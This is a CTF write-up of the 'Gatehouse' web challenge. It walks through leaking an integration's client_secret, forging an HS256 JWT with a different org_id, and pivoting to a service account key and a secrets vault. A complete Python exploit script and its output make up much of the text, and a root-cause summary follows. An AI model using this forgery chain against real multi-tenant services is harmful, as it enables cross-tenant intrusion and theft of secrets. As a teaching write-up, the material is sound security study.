---
title: "Gatehouse"
ctf: "RxR CTF"
date: 2026-11-27
category: web
difficulty: medium
points: 100
flag_format: "RxR{...}"
author: "Buffy"
---

# Gatehouse

Integration JWTs here are signed properly with HS256, but nobody bothered to bind the `org_id` claim to the integration's actual owning org. So I could sign my own token with a secret I was allowed to read and just claim I belonged to the internal organization.

## Getting a signing secret

I logged in as `redx@redx.io / RedX2026!`. `/api/developer/docs` spells out that integration tokens are HS256 JWTs with claims `sub, client_id, org_id, type`, signed by the integration's `client_secret`. As a Veridian member with `integrations:read`, I could fetch:

- `GET /api/integrations/org_veridian_analytics_01/integ_veridian_github_01` -> leaks `client_secret`.

## Forging a cross-tenant token and pivoting to the vault

I signed a JWT with that leaked secret but set `org_id=org_gatehouse_internal_01`. Used it as `Authorization: Bearer <token>` to list the internal service accounts, grabbed the one with a `vault:read` scope and its API key, then read the internal vault with `X-Service-Account-Key`:

```python
#!/usr/bin/env python3
import base64, json, hmac, hashlib, sys, requests

base = sys.argv[1].rstrip("/")
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0"

# Login
s.post(f"{base}/api/auth/login", json={"email": "redx@redx.io", "password": "RedX2026!"}, timeout=30).raise_for_status()

# Leak integration secret
integ = s.get(f"{base}/api/integrations/org_veridian_analytics_01/integ_veridian_github_01", timeout=30).json()["integration"]
secret = integ["client_secret"].encode()

# Forge JWT with internal org_id
def b64(d):
    return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=")

header = {"alg": "HS256", "typ": "JWT"}
payload = {
    "sub": integ["id"],
    "client_id": integ["client_id"],
    "org_id": "org_gatehouse_internal_01",
    "type": "integration",
}
msg = b64(header) + b"." + b64(payload)
sig = base64.urlsafe_b64encode(hmac.new(secret, msg, hashlib.sha256).digest()).rstrip(b"=")
tok = (msg + b"." + sig).decode()

hdr = {"Authorization": f"Bearer {tok}"}
sas = s.get(f"{base}/api/service-accounts/", headers=hdr, timeout=30).json()["service_accounts"]
sa = next(x for x in sas if "vault:read" in x["scopes"])
key = s.get(f"{base}/api/service-accounts/{sa['id']}/key", headers=hdr, timeout=30).json()["service_account"]["api_key"]

vault = s.get(f"{base}/api/vault/org_gatehouse_internal_01/secrets",
              headers={"X-Service-Account-Key": key}, timeout=30).json()
for sec in vault["secrets"]:
    if "RxR{" in sec.get("value", ""):
        print(sec["value"])
```

```console
$ python3 solve.py https://5e6fc192-1b9d-4676-980f-94fd32572001.redx.site
RxR{01bdae89-489e-4ca8-96d0-0a1b8098ca9d}
```

## Flag

```
RxR{01bdae89-489e-4ca8-96d0-0a1b8098ca9d}
```

## What I took from it

- Root cause: integration JWT verification checks HS256 signature but trusts attacker-controlled `org_id` claim without binding it to the integration's owning org, enabling cross-tenant authorization.
- Impact chain: integration secret disclosure -> forged cross-tenant integration token -> internal service account key disclosure -> internal vault secret read.
